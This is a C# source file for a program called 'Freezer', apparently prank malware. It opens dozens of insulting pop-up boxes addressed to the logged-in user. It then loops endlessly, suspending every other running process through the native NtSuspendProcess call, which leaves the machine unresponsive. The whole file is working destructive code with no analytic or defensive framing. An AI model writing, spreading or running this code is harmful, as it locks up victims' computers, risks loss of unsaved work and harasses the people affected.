using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Threading;
using System.Windows.Forms;

namespace Freezer
{
    internal class Program
    {
        [DllImport("ntdll.dll")]
        public static extern void NtSuspendProcess(IntPtr processHandle);
        public static void FreezeProcess(Process p)
        {
            IntPtr handle;
            handle = p.Handle; // Sets the handle to the processes handle
            NtSuspendProcess(handle);
        }

        static void Main(string[] args) 
        {
            Random rand = new Random();

            for (int i = 0; i < rand.Next(50, 128); i++)
            {
                new Thread(() => MessageBox.Show("Your PC is gonna be unresponsive you DUMBASS!", $"Dear {Environment.UserName}", MessageBoxButtons.OK, MessageBoxIcon.Error)).Start();
            }

            while (true)
            {
                foreach (Process p in Process.GetProcesses())
                {
                    if (p.ProcessName != "Freezer")
                    {
                        try { FreezeProcess(p); } catch { }
                    }
                }
            }
        }
    }
}
